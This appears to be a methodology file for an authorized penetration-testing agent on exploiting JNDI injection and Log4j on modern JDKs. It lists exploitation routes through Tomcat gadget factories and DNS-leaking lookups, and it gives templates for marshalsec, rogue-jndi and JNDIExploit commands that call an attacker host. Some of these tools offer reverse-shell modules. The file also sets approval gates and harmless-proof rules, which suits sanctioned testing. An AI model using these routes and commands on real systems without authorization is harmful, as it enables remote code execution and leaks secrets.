# JNDI Injection on Modern JDKs and Log4j Variants

Extends `code-ssi-jndi.md` (payload placement, OOB confirmation, marshalsec referral). Use when the `${jndi:…}` or `new InitialContext().lookup(<input>)` callback **fires** (DNS/LDAP hit) but remote class loading does not run code (the normal state on current JDKs).

**Gates**: confirming the lookup (DNS/LDAP callback to an approved listener) is the default proof. Anything that executes code, writes files or fetches a remote XML/class needs an approved gate naming the exact command; use a harmless marker (create `/tmp/jndi-marker-<id>` in a lab, or an out-of-band DNS resolution of a unique name), never a reverse shell without a shell gate (`skill_ref('internal-methodology', 'c2-shells')`). Listeners use harness-allocated ports (`listener_request`).

## Step 1 — Establish what the JVM allows

| Control | Version where it became restrictive | Effect |
|---|---|---|
| `com.sun.jndi.rmi.object.trustURLCodebase=false` | 8u121 / 7u131 / 6u141 | RMI remote codebase class loading off |
| `com.sun.jndi.ldap.object.trustURLCodebase=false` | 8u191 / 7u201 / 6u211 / 11.0.1 | LDAP remote codebase class loading off |
| `com.sun.jndi.ldap.object.trustSerialData` | added in newer JDK lines (check the release notes for the JDK found) | limits serialized-object results from LDAP |
| Log4j **2.15.0** | message lookups still reachable in some non-default configs | partial fix |
| Log4j **2.16.0 / 2.17.0+** | lookups removed from messages / JNDI restricted | fixed for `${jndi:}` in log messages; separate CVEs address config-supplied lookups |

Fingerprint the JDK (error pages, `java.version` via an exposed endpoint, container image tag, a harmless `${java:version}` lookup on Log4j when lookups are enabled) before choosing a route. On a newer JDK the **remote class** route (marshalsec/Exploit.class) is dead; only the routes below remain.

## Step 2 — Remaining routes

1. **Local-gadget object factories** (the factory class already on the target's classpath builds the object from attacker-supplied reference attributes):
   - Tomcat `org.apache.naming.factory.BeanFactory` + an EL/script evaluator (`javax.el.ELProcessor`, Groovy `GroovyShell`). Requires Tomcat on the classpath and a build whose `BeanFactory` still honours `forceString` (later releases restricted it; confirm against the version found).
   - Tomcat `org.apache.catalina.users.MemoryUserDatabaseFactory`: attacker-controlled `pathname` makes the server fetch and parse a remote `tomcat-users.xml` (an XXE/SSRF primitive in itself) and, with `readonly=false`, `save()` writes the user database to a path (file-write route). The fetch alone is a safe confirmation: it needs only an HTTP listener that logs the request.
   - Other factories on common classpaths (database pool factories such as Tomcat DBCP, application-server factories): match against the actual jar inventory (SCA/`classpath` leak) instead of spraying.
2. **Serialized object over LDAP (`javaSerializedData`)**: lands in a deserialization sink; works only if the JDK still trusts serial data and a gadget chain exists in the classpath → `skill_ref('web-injection-deserialization', 'java')` for gadget choice and OOB-canary rule (URLDNS first).
3. **Information-only lookups**: `${env:…}`, `${sys:…}`, `${java:…}`, `${ctx:…}` over DNS leak data through the hostname even where no code path exists (blind confirmation, and a real information-disclosure finding when secrets appear); keep to non-secret probes (`${java:version}`, `${hostName}`) in the proof.
4. **Log4j 1.x** (EOL) is not exploitable through request-borne `${jndi:}` lookups because 1.x has no lookup syntax; its exposures are configuration- or deserialization-driven: `JMSAppender` with attacker-reachable JNDI names (CVE-2021-4104), `SocketServer`/`SocketAppender` deserialization (CVE-2019-17571). Prove only by reading the shipped config/version; do not send `${jndi}` and report "not vulnerable to Log4Shell" on a 1.x-only stack without checking for 2.x.

## Step 3 — Tool command shapes (verify with `--help`; forks vary)

| Tool | Use |
|---|---|
| `marshalsec` | `java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://<ATTACKER>:<HTTP_PORT>/#Exploit" <LDAP_PORT>` — remote-class route only |
| `rogue-jndi` (Veracode) | `java -jar RogueJndi-*.jar --command "<cmd>" --hostname "<ATTACKER>"` — serves several local-gadget routes (Tomcat BeanFactory, Groovy, WebSphere) |
| `JNDI-Injection-Exploit` / `JNDIExploit` forks | `-i <ATTACKER-IP>` plus a port; per-payload URIs of the form `ldap://<ATTACKER>:<port>/<route>/...` printed at startup; some include Basic/Command, Deserialization and reverse-shell modules — pick the harmless command module for proof |
| `interactsh-client` / Burp Collaborator | confirmation channel for DNS/HTTP callbacks (operator-provisioned: `command -v interactsh-client`, hand back the prerequisite if absent) |

These Java tools are not in the image (operator-provisioned): check the jar's presence and the Java runtime first, and hand back the missing prerequisite. Bind listeners only to harness-allocated ports.

## Negative controls and false positives

- A DNS hit proves the lookup resolved, not that code runs; do not report RCE from a callback alone.
- A WAF-blocked payload (`${jndi` stripped) is not proof of a patched app: try the obfuscations in `code-ssi-jndi.md` once, record the response difference, then stop.
- Callback from the **WAF/log pipeline** rather than the app (different source IP/time) is a downstream-log finding; record the source.

## Completion

Record: sink and entry point, JDK/Log4j version evidence, which restriction row applied, the route attempted, the callback or marker evidence, the command or fetch actually performed (with gate id), and cleanup of any file written.
